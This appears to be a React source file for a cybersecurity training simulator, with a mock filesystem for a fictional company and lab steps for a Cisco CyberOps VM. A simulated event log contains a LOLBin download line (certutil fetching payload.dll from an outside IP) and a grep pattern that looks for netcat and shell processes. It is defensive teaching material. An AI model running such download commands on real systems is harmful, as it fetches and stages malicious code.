// Zone-aware embedded simulator for university concepts
// Provides interactive simulations where possible, Cisco NetAcad VM instructions as fallback

import { useState, useMemo } from "react";
import { Link } from "react-router-dom";
import { Card, CardContent } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Badge } from "@/components/ui/badge";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { InteractiveTerminal } from "@/components/ui/InteractiveTerminal";
import { SecurityTermHighlighter } from "@/components/university/SecurityTermHighlighter";
import {
  Monitor, Terminal, Network, Shield, Eye, Search, FileText,
  HardDrive, Cpu, Binary, Cloud, Lock, Users, AlertTriangle,
  CheckCircle2, Copy, ExternalLink, Laptop, Server
} from "lucide-react";
import { cn } from "@/lib/utils";
import type { ConceptContent } from "@/data/universityProgramContent";

interface Props {
  concept: ConceptContent;
  zoneLabel?: string;
  simRoute?: string;
}

// ═══════════════════════════════════════════════════════════════
// Concept-specific filesystem & command data for terminal sims
// ═══════════════════════════════════════════════════════════════

const conceptFileSystems: Record<string, Record<string, any>> = {
  "digital-data": {
    home: { type: "dir", name: "home", children: {
      analyst: { type: "dir", name: "analyst", children: {
        documents: { type: "dir", name: "documents", children: {
          "project-alpha.docx": { type: "file", name: "project-alpha.docx", content: "Classification: CONFIDENTIAL\nProject Alpha — AstraNova R&D\nAuthor: J. Chen, Engineering\nCreated: 2026-01-15\nLast Modified: 2026-02-28\n\nThis document contains proprietary design specifications for\nthe next-generation firewall module. Distribution restricted\nto authorized personnel only.\n\n[DLP Tag: Confidential-Engineering]", size: "24KB", permissions: "-rw-r-----" },
          "meeting-notes.txt": { type: "file", name: "meeting-notes.txt", content: "Classification: INTERNAL\nWeekly Team Standup — March 3, 2026\n\nAttendees: Security Team\n- Reviewed Q1 incident stats\n- New phishing campaign targeting finance\n- EDR rollout 94% complete\n- Action: Update runbooks by Friday", size: "1.2KB", permissions: "-rw-r--r--" },
          "company-brochure.pdf": { type: "file", name: "company-brochure.pdf", content: "Classification: PUBLIC\nAstraNova Technologies — Company Overview\nPublic marketing material\nApproved for external distribution", size: "4.5MB", permissions: "-rw-r--r--" },
          "employee-salaries.xlsx": { type: "file", name: "employee-salaries.xlsx", content: "Classification: RESTRICTED\n⚠ WARNING: This file contains PII\nEmployee salary data — HR Department\nAccess restricted to HR-Admin group only\n\n[DLP VIOLATION: File found outside HR VLAN share]", size: "156KB", permissions: "-rw-------" },
          "passwords.txt": { type: "file", name: "passwords.txt", content: "⚠ POLICY VIOLATION DETECTED\nadmin / P@ssw0rd123!\nbackup_svc / Backup2026!\n\n[CRITICAL: Plaintext credentials — violates AstraNova Security Policy 4.2]", size: "89B", permissions: "-rw-rw-rw-" },
        }},
        downloads: { type: "dir", name: "downloads", children: {
          "vpn-config.ovpn": { type: "file", name: "vpn-config.ovpn", content: "Classification: CONFIDENTIAL\nAstraNova VPN Configuration\nRemote: vpn.astranova.corp:443\nCert: /etc/openvpn/client.crt\nKey: /etc/openvpn/client.key\n\n[Contains private key — must be encrypted]", size: "2.1KB", permissions: "-rw-------" },
          "setup.exe": { type: "file", name: "setup.exe", content: "⚠ SUSPICIOUS: Unsigned executable\nSHA256: a3f2b8c1d4e5f6a7b8c9d0e1f2a3b4c5...\nDownloaded from: update-service-cdn.xyz\nNo digital signature found\n\n[EDR: Flagged as potentially malicious]", size: "8.4MB", permissions: "-rwxr-xr-x" },
        }},
      }}
    }}
  },
  "binary-basics": {
    home: { type: "dir", name: "home", children: {
      analyst: { type: "dir", name: "analyst", children: {
        "network-addresses.txt": { type: "file", name: "network-addresses.txt", content: "═══ AstraNova Network Segments ═══\n\nSOC VLAN (100):     10.10.100.0/24\n  Binary: 00001010.00001010.01100100.00000000\n  Mask:   11111111.11111111.11111111.00000000\n  Hosts:  254 usable\n\nEmployee VLAN (50): 10.10.50.0/24\n  Binary: 00001010.00001010.00110010.00000000\n\nServer VLAN (10):   10.10.10.0/24\n  Binary: 00001010.00001010.00001010.00000000\n\nDMZ VLAN (200):     10.10.200.0/24\n  Binary: 00001010.00001010.11001000.00000000", size: "580B", permissions: "-rw-r--r--" },
        "hex-payload.bin": { type: "file", name: "hex-payload.bin", content: "Hex dump of suspicious payload:\n\n0000: 4d 5a 90 00 03 00 00 00  MZ......\n0008: 04 00 00 00 ff ff 00 00  ........\n0010: b8 00 00 00 00 00 00 00  ........\n0018: 40 00 00 00 00 00 00 00  @.......\n\nMZ header detected — Windows PE executable\nThis is the magic number for a .exe file", size: "256B", permissions: "-r--r--r--" },
        "mac-addresses.txt": { type: "file", name: "mac-addresses.txt", content: "═══ AstraNova Device MAC Addresses ═══\n\nCore Switch:  00:1A:2B:3C:4D:5E\n  Binary: 00000000:00011010:00101011:00111100:01001101:01011110\n  OUI: Cisco Systems\n\nSOC WKS-01:   AA:BB:CC:DD:EE:01\n  Binary: 10101010:10111011:11001100:11011101:11101110:00000001\n\nFirewall:     08:00:27:A1:B2:C3\n  Binary: 00001000:00000000:00100111:10100001:10110010:11000011\n  OUI: VirtualBox (Lab VM)", size: "420B", permissions: "-rw-r--r--" },
      }}
    }}
  },
  "operating-systems": {
    home: { type: "dir", name: "home", children: {
      analyst: { type: "dir", name: "analyst", children: {
        "event-logs": { type: "dir", name: "event-logs", children: {
          "security-4624.log": { type: "file", name: "security-4624.log", content: "═══ Windows Event ID 4624 — Successful Logon ═══\n\nEvent Time: 2026-03-06 08:14:02 UTC\nLogon Type: 10 (RemoteInteractive — RDP)\nAccount: j.chen\nSource IP: 10.10.50.45\nWorkstation: WKS-ENG-12\nAuth Package: Negotiate\n\nEvent Time: 2026-03-06 08:15:30 UTC\nLogon Type: 3 (Network — SMB/CIFS)\nAccount: svc_backup\nSource IP: 10.10.10.5\nWorkstation: SRV-BACKUP-01\n\n⚠ Event Time: 2026-03-06 03:42:11 UTC\nLogon Type: 10 (RemoteInteractive)\nAccount: admin.temp\nSource IP: 203.0.113.45\nWorkstation: UNKNOWN\n[ALERT: After-hours RDP from external IP!]", size: "680B", permissions: "-r--r--r--" },
          "security-4688.log": { type: "file", name: "security-4688.log", content: "═══ Windows Event ID 4688 — Process Creation ═══\n\n08:14:18 | PID: 4872 | powershell.exe\n  Parent: winword.exe (PID: 3204)\n  Command: powershell -enc JABjAGwAaQBlAG4AdAA=\n  User: j.chen\n  [⚠ SUSPICIOUS: PowerShell spawned by Word!]\n\n08:14:22 | PID: 5100 | cmd.exe\n  Parent: powershell.exe (PID: 4872)\n  Command: cmd /c whoami & ipconfig /all\n  [⚠ Recon activity detected]\n\n08:14:35 | PID: 5244 | certutil.exe\n  Parent: cmd.exe (PID: 5100)\n  Command: certutil -urlcache -split -f http://198.51.100.23/payload.dll\n  [🔴 CRITICAL: LOLBin file download!]", size: "520B", permissions: "-r--r--r--" },
        }},
        "system-info.txt": { type: "file", name: "system-info.txt", content: "═══ AstraNova Workstation — WKS-ENG-12 ═══\n\nOS: Windows 11 Enterprise 23H2\nKernel: NT 10.0.22631\nDomain: ASTRANOVA.CORP\nPatch Level: KB5034765 (Feb 2026)\nDefender: v1.405.651.0 (Current)\nEDR: CrowdStrike Falcon v7.14\nFirewall: Enabled (Domain Profile)\nBitLocker: Enabled (XTS-AES-256)\nTPM: v2.0 Present\nSecure Boot: Enabled\nLast Reboot: 2026-03-05 22:30:00", size: "380B", permissions: "-r--r--r--" },
      }}
    }}
  },
  "file-systems": {
    home: { type: "dir", name: "home", children: {
      analyst: { type: "dir", name: "analyst", children: {
        "mft-timeline.txt": { type: "file", name: "mft-timeline.txt", content: "═══ NTFS $MFT Timeline — WKS-ENG-12 ═══\n\n2026-03-06 09:14:02 [BORN]     C:\\Users\\j.chen\\Documents\\project-alpha.docx\n2026-03-06 09:14:02 [MODIFIED] C:\\Users\\j.chen\\Documents\\project-alpha.docx\n2026-03-06 10:30:15 [ACCESSED] C:\\Users\\j.chen\\Documents\\project-alpha.docx\n2026-03-06 15:32:44 [ACCESSED] C:\\Users\\j.chen\\Documents\\project-alpha.docx\n2026-03-06 15:32:45 [BORN]     E:\\USB_DRIVE\\project-alpha.docx ← USB COPY!\n2026-03-06 15:33:01 [MODIFIED] E:\\USB_DRIVE\\project-alpha.docx\n\n⚠ ADS Found:\n2026-03-06 11:20:00 [BORN]     C:\\Users\\j.chen\\Documents\\notes.txt:hidden.ps1\n  → Alternate Data Stream contains PowerShell script!\n  → Size: 2.4KB | Hidden from standard directory listing", size: "620B", permissions: "-r--r--r--" },
        "disk-layout.txt": { type: "file", name: "disk-layout.txt", content: "═══ Disk Partition Layout — WKS-ENG-12 ═══\n\nDisk 0: Samsung 970 EVO Plus 512GB NVMe\n├── Partition 1: EFI System (100MB) FAT32\n├── Partition 2: MSR (16MB)\n├── Partition 3: Windows (475GB) NTFS — BitLocker Encrypted\n│   ├── Used:  285GB (60%)\n│   ├── Free:  190GB (40%)\n│   └── Journal: Clean (last checkpoint 03:00 UTC)\n└── Partition 4: Recovery (1GB) NTFS\n\nForensic Notes:\n- Write blocker: Tableau T35u connected\n- Image hash (SHA-256): d4e5f6a7b8c9...\n- Chain of custody: Analyst M. Kumar, badge #1247", size: "450B", permissions: "-r--r--r--" },
      }}
    }}
  },
};

// ═══════════════════════════════════════════════════════════════
// Cisco NetAcad VM Lab Instructions per concept
// ═══════════════════════════════════════════════════════════════

interface VmInstruction {
  title: string;
  vmSetup: string;
  steps: string[];
  expectedOutput: string;
  tips: string[];
}

const vmInstructions: Record<string, VmInstruction> = {
  "digital-data": {
    title: "File Classification on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst (password: cyberops)",
    steps: [
      "Open Terminal and navigate to /home/analyst/lab-files/",
      "Run: ls -la to list all files with permissions and sizes",
      "Run: file * to identify file types (text, binary, encrypted)",
      "Create classification.txt and categorize each file as Public, Internal, Confidential, or Restricted",
      "Run: find /home/analyst -name '*.txt' -exec grep -l 'password\\|secret\\|key' {} \\; to find policy violations",
      "Document findings with: echo 'VIOLATION: [filename] - [reason]' >> audit-report.txt"
    ],
    expectedOutput: "A classification audit report identifying at least 3 policy violations in the home directory",
    tips: ["Use 'cat' to read file contents before classifying", "Check file permissions with 'stat' for access control issues", "Look for hidden files with 'ls -la'"]
  },
  "binary-basics": {
    title: "Binary & Hex Conversion on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Open Terminal and run: python3 -c \"print(bin(int('10.10.100.1'.split('.')[0])))\" to convert IP octets",
      "Use bc calculator: echo 'obase=2; 192' | bc to convert decimal to binary",
      "Run: echo -n 'Hello' | xxd to see hex representation of ASCII",
      "Decode Base64: echo 'SGVsbG8gV29ybGQ=' | base64 -d",
      "Examine a packet header: sudo tcpdump -c 1 -xx -i eth0",
      "Convert MAC address to binary using Python: python3 -c \"print(':'.join(format(int(x,16),'08b') for x in 'AA:BB:CC:DD:EE:FF'.split(':')))\""
    ],
    expectedOutput: "Converted all AstraNova subnet IPs to binary and decoded at least 3 Base64 strings",
    tips: ["Use 'printf' for quick hex: printf '%x\\n' 255", "Python is your best friend for conversions", "Remember: each hex digit = 4 binary bits"]
  },
  "storage-systems": {
    title: "Storage Analysis on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Run: df -h to view filesystem disk usage",
      "Run: lsblk to list block devices and partitions",
      "Run: fdisk -l /dev/sda to examine partition table (may need sudo)",
      "Check mount points: mount | grep '^/dev'",
      "Examine filesystem type: file -s /dev/sda1",
      "Check for deleted files in /tmp: ls -la /tmp/.* 2>/dev/null"
    ],
    expectedOutput: "A complete disk layout report with partition types, sizes, and mount points",
    tips: ["Use 'du -sh *' in directories to check space usage", "Look for unusually large files that might contain exfiltrated data"]
  },
  "operating-systems": {
    title: "OS Security Audit on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Run: uname -a to identify kernel version",
      "Check running services: systemctl list-units --type=service --state=running",
      "Review user accounts: cat /etc/passwd | grep -v nologin",
      "Check sudo permissions: sudo cat /etc/sudoers",
      "Review scheduled tasks: crontab -l && ls /etc/cron.d/",
      "Check firewall: sudo iptables -L -n || sudo ufw status"
    ],
    expectedOutput: "An OS baseline report with kernel version, running services, and user audit",
    tips: ["Compare against CIS benchmarks for Linux", "Look for unauthorized users with UID 0 (root equivalent)"]
  },
  "file-systems": {
    title: "File System Forensics on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Check filesystem type: df -T",
      "View file timestamps: stat /home/analyst/lab-files/*",
      "Find recently modified files: find / -mtime -1 -type f 2>/dev/null | head -20",
      "Check file integrity: md5sum /home/analyst/lab-files/* > checksums.txt",
      "Look for hidden content: find /home -name '.*' -type f",
      "Build timeline: ls -lt --time=ctime /var/log/ | head -20"
    ],
    expectedOutput: "A forensic timeline from file metadata showing file access patterns",
    tips: ["Use 'stat' for MACB times on Linux", "ext4 journals can be examined with debugfs"]
  },
  "processes": {
    title: "Process Investigation on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Run: ps aux to list all running processes",
      "Identify suspicious processes: ps aux | grep -E '(nc|ncat|bash|python|perl)' ",
      "Check process tree: pstree -p",
      "Monitor real-time: top -b -n 1 | head -30",
      "Check open network connections: netstat -tulnp || ss -tulnp",
      "Investigate specific PID: ls -la /proc/[PID]/exe && cat /proc/[PID]/cmdline"
    ],
    expectedOutput: "Process investigation report identifying parent-child relationships and network connections",
    tips: ["Unusual parent processes (e.g., apache spawning bash) indicate compromise", "Check /proc/[PID]/fd for open file descriptors"]
  },
  "ip-addressing": {
    title: "IP Addressing & Subnetting on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Run: ip addr show to view all interfaces and IPs",
      "Check routing table: ip route show",
      "Calculate subnets: ipcalc 10.10.100.0/24 (install with apt if needed)",
      "Test connectivity: ping -c 4 10.10.10.1",
      "Trace route: traceroute 8.8.8.8",
      "ARP table: arp -a || ip neigh show"
    ],
    expectedOutput: "Network documentation with IP ranges, subnets, and routing paths",
    tips: ["Use ipcalc for quick subnet math", "Compare ARP table with known device inventory"]
  },
  "dns": {
    title: "DNS Investigation on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Query DNS: nslookup astranova.corp",
      "Detailed lookup: dig astranova.corp ANY",
      "Check DNS cache/config: cat /etc/resolv.conf",
      "Monitor DNS traffic: sudo tcpdump -i eth0 port 53 -c 20",
      "Reverse lookup: nslookup 10.10.10.5",
      "Check for DNS tunneling: sudo tcpdump -i eth0 port 53 -w dns-capture.pcap"
    ],
    expectedOutput: "DNS investigation report with resolved addresses and traffic analysis",
    tips: ["Long TXT records or unusual subdomains may indicate DNS tunneling", "Compare resolved IPs against known infrastructure"]
  },
  "authentication": {
    title: "Authentication Analysis on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Check auth logs: sudo cat /var/log/auth.log | tail -50",
      "Find failed logins: grep 'Failed password' /var/log/auth.log",
      "List logged-in users: who && last | head -20",
      "Check PAM configuration: cat /etc/pam.d/common-auth",
      "Review password policy: chage -l analyst",
      "Check SSH config: cat /etc/ssh/sshd_config | grep -v '^#' | grep -v '^$'"
    ],
    expectedOutput: "Authentication audit report with failed login analysis and policy review",
    tips: ["Multiple failed logins from one IP = brute force", "Check for 'Accepted' logins at unusual hours"]
  },
  "malware": {
    title: "Malware Analysis Basics on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Check for suspicious files: find /tmp /var/tmp -type f -executable",
      "Compute file hashes: sha256sum /tmp/suspicious-file",
      "Check file type: file /tmp/suspicious-file",
      "Examine strings: strings /tmp/suspicious-file | head -50",
      "Check network connections: netstat -tulnp | grep ESTABLISHED",
      "Review cron for persistence: crontab -l && cat /etc/crontab"
    ],
    expectedOutput: "Malware triage report with IOCs (hashes, strings, network indicators)",
    tips: ["Never execute suspicious files outside a sandbox", "Look for Base64 encoded strings — common in payloads"]
  },
  "security-monitoring": {
    title: "Log Monitoring on CyberOps Workstation VM",
    vmSetup: "Open VirtualBox → Start 'CyberOps Workstation' VM → Login as analyst",
    steps: [
      "Monitor system logs in real-time: tail -f /var/log/syslog",
      "Search auth events: grep -i 'session opened\\|session closed' /var/log/auth.log",
      "Check kernel messages: dmesg | tail -30",
      "Review application logs: ls -la /var/log/ && cat /var/log/apache2/access.log 2>/dev/null",
      "Set up log monitoring: sudo journalctl -f --priority=err",
      "Create alert script: Write a bash script that greps for 'Failed password' and counts occurrences"
    ],
    expectedOutput: "A log monitoring setup with real-time alerts for security events",
    tips: ["Use 'journalctl' for systemd-based logs", "Pipe log output through 'grep' and 'awk' for filtering"]
  },
};

// ═══════════════════════════════════════════════════════════════
// Main Component
// ═══════════════════════════════════════════════════════════════

export function ConceptSimulator({ concept, zoneLabel, simRoute }: Props) {
  const [activeMode, setActiveMode] = useState<"platform" | "vm">("platform");

  const hasTerminalSim = !!conceptFileSystems[concept.id];
  const hasVmInstructions = !!vmInstructions[concept.id];

  // Build terminal filesystem for this concept
  const terminalFs = useMemo(() => {
    return conceptFileSystems[concept.id] || conceptFileSystems["digital-data"];
  }, [concept.id]);

  const vmData = vmInstructions[concept.id];

  // Determine concept hostname for terminal
  const hostname = concept.day <= 2 ? "wks-eng-12" : concept.day <= 3 ? "fw-core-01" : concept.day <= 4 ? "dc-astranova" : "soc-console";

  return (
    <div className="space-y-4">
      {/* Mode Selector */}
      <div className="flex items-center gap-2 p-1 bg-secondary/30 rounded-lg border border-border/30">
        <button
          onClick={() => setActiveMode("platform")}
          className={cn(
            "flex-1 flex items-center justify-center gap-2 px-4 py-2.5 rounded-md text-sm font-medium transition-all",
            activeMode === "platform"
              ? "bg-primary/10 text-primary border border-primary/30 shadow-sm"
              : "text-muted-foreground hover:text-foreground"
          )}
        >
          <Monitor className="w-4 h-4" />
          Platform Simulator
        </button>
        <button
          onClick={() => setActiveMode("vm")}
          className={cn(
            "flex-1 flex items-center justify-center gap-2 px-4 py-2.5 rounded-md text-sm font-medium transition-all",
            activeMode === "vm"
              ? "bg-primary/10 text-primary border border-primary/30 shadow-sm"
              : "text-muted-foreground hover:text-foreground"
          )}
        >
          <Laptop className="w-4 h-4" />
          Cisco NetAcad VM
        </button>
      </div>

      {/* Platform Simulator Mode */}
      {activeMode === "platform" && (
        <div className="space-y-4">
          {/* Embedded Interactive Terminal */}
          <Card className="border-primary/20 overflow-hidden">
            <div className="px-4 py-2 border-b border-border/30 bg-secondary/30 flex items-center justify-between">
              <div className="flex items-center gap-2">
                <Terminal className="w-4 h-4 text-primary" />
                <span className="text-xs font-bold uppercase tracking-wider text-primary">
                  AstraNova Terminal — {concept.title}
                </span>
              </div>
              <Badge variant="outline" className="text-[10px]">{zoneLabel || "Interactive"}</Badge>
            </div>
            <div className="h-[320px]">
              <InteractiveTerminal
                hostname={hostname}
                username="analyst"
                initialFiles={terminalFs}
                className="h-full rounded-none border-0"
              />
            </div>
          </Card>

          {/* Quick Commands Reference */}
          <Card className="border-border/30">
            <CardContent className="p-4">
              <h4 className="text-sm font-bold mb-3 flex items-center gap-2">
                <FileText className="w-4 h-4 text-primary" />
                Investigation Commands for {concept.title}
              </h4>
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
                {concept.project.steps.map((step, i) => (
                  <div key={i} className="flex items-start gap-2 px-3 py-2 rounded-lg bg-secondary/20 border border-border/20 text-xs">
                    <span className="text-primary font-mono font-bold shrink-0">{i + 1}.</span>
                    <SecurityTermHighlighter text={step} />
                  </div>
                ))}
              </div>
            </CardContent>
          </Card>

          {/* Launch Full Simulation */}
          {simRoute && (
            <Card className="border-primary/10 bg-primary/5">
              <CardContent className="p-4 flex items-center justify-between">
                <div>
                  <p className="text-sm font-medium">Need the full AstraNova environment?</p>
                  <p className="text-xs text-muted-foreground">Open the complete enterprise simulation with network topology, SIEM, and EDR</p>
                </div>
                <Button asChild size="sm" variant="outline" className="gap-1.5">
                  <Link to={simRoute}>
                    <ExternalLink className="w-3.5 h-3.5" /> Full Simulation
                  </Link>
                </Button>
              </CardContent>
            </Card>
          )}
        </div>
      )}

      {/* Cisco NetAcad VM Mode */}
      {activeMode === "vm" && (
        <div className="space-y-4">
          {vmData ? (
            <>
              {/* VM Setup */}
              <Card className="border-amber-500/20 bg-amber-500/5">
                <CardContent className="p-4">
                  <div className="flex items-center gap-2 mb-2">
                    <Laptop className="w-4 h-4 text-amber-400" />
                    <span className="text-sm font-bold text-amber-400">{vmData.title}</span>
                  </div>
                  <div className="bg-background/60 rounded-lg px-3 py-2 border border-border/30 mb-3">
                    <p className="text-xs font-mono text-foreground/80">{vmData.vmSetup}</p>
                  </div>
                  <Badge variant="outline" className="text-[10px]">Cisco CyberOps Essentials VM on VirtualBox</Badge>
                </CardContent>
              </Card>

              {/* Step-by-Step Lab Instructions */}
              <Card className="border-border/50">
                <CardContent className="p-4">
                  <h4 className="text-sm font-bold mb-3 flex items-center gap-2">
                    <CheckCircle2 className="w-4 h-4 text-primary" /> Lab Steps
                  </h4>
                  <div className="space-y-3">
                    {vmData.steps.map((step, i) => (
                      <div key={i} className="flex items-start gap-3">
                        <span className="w-6 h-6 rounded-full bg-primary/20 text-primary text-xs flex items-center justify-center font-bold shrink-0">{i + 1}</span>
                        <div className="flex-1">
                          {step.includes(":") ? (
                            <div>
                              <span className="text-sm font-medium">{step.split(":")[0]}:</span>
                              <code className="block mt-1 px-3 py-1.5 rounded bg-secondary/40 border border-border/30 text-xs font-mono text-foreground/90">
                                {step.split(":").slice(1).join(":").trim()}
                              </code>
                            </div>
                          ) : (
                            <p className="text-sm"><SecurityTermHighlighter text={step} /></p>
                          )}
                        </div>
                      </div>
                    ))}
                  </div>
                </CardContent>
              </Card>

              {/* Expected Output */}
              <Card className="border-emerald-500/20 bg-emerald-500/5">
                <CardContent className="p-4">
                  <div className="flex items-center gap-2 mb-2">
                    <CheckCircle2 className="w-4 h-4 text-emerald-400" />
                    <span className="text-sm font-bold text-emerald-400">Expected Outcome</span>
                  </div>
                  <p className="text-sm text-foreground/80">{vmData.expectedOutput}</p>
                </CardContent>
              </Card>

              {/* Pro Tips */}
              <Card className="border-border/30">
                <CardContent className="p-4">
                  <h4 className="text-sm font-bold mb-2 flex items-center gap-2">
                    <AlertTriangle className="w-4 h-4 text-amber-400" /> Tips
                  </h4>
                  <ul className="space-y-1">
                    {vmData.tips.map((tip, i) => (
                      <li key={i} className="text-xs text-muted-foreground flex items-start gap-2">
                        <span className="text-amber-400 mt-0.5">•</span>
                        <SecurityTermHighlighter text={tip} />
                      </li>
                    ))}
                  </ul>
                </CardContent>
              </Card>
            </>
          ) : (
            /* Fallback generic VM instructions */
            <Card className="border-amber-500/20 bg-amber-500/5">
              <CardContent className="p-6 text-center">
                <Laptop className="w-10 h-10 mx-auto mb-3 text-amber-400/60" />
                <h3 className="font-display text-lg font-bold mb-2">Cisco NetAcad VM Lab</h3>
                <p className="text-sm text-muted-foreground mb-4">
                  Open the <span className="text-amber-400 font-medium">CyberOps Workstation VM</span> in VirtualBox and complete the following:
                </p>
                <div className="text-left space-y-2 max-w-md mx-auto">
                  <div className="px-3 py-2 bg-background/60 rounded-lg border border-border/30">
                    <code className="text-xs font-mono">1. Start VM → Login as analyst (password: cyberops)</code>
                  </div>
                  <div className="px-3 py-2 bg-background/60 rounded-lg border border-border/30">
                    <code className="text-xs font-mono">2. Open Terminal</code>
                  </div>
                  <div className="px-3 py-2 bg-background/60 rounded-lg border border-border/30">
                    <code className="text-xs font-mono">3. Follow the Hands-On Lab steps for "{concept.title}"</code>
                  </div>
                </div>
                <p className="text-xs text-muted-foreground/60 mt-4">
                  Apply the same investigation steps from the platform lab using real Linux commands
                </p>
              </CardContent>
            </Card>
          )}
        </div>
      )}
    </div>
  );
}
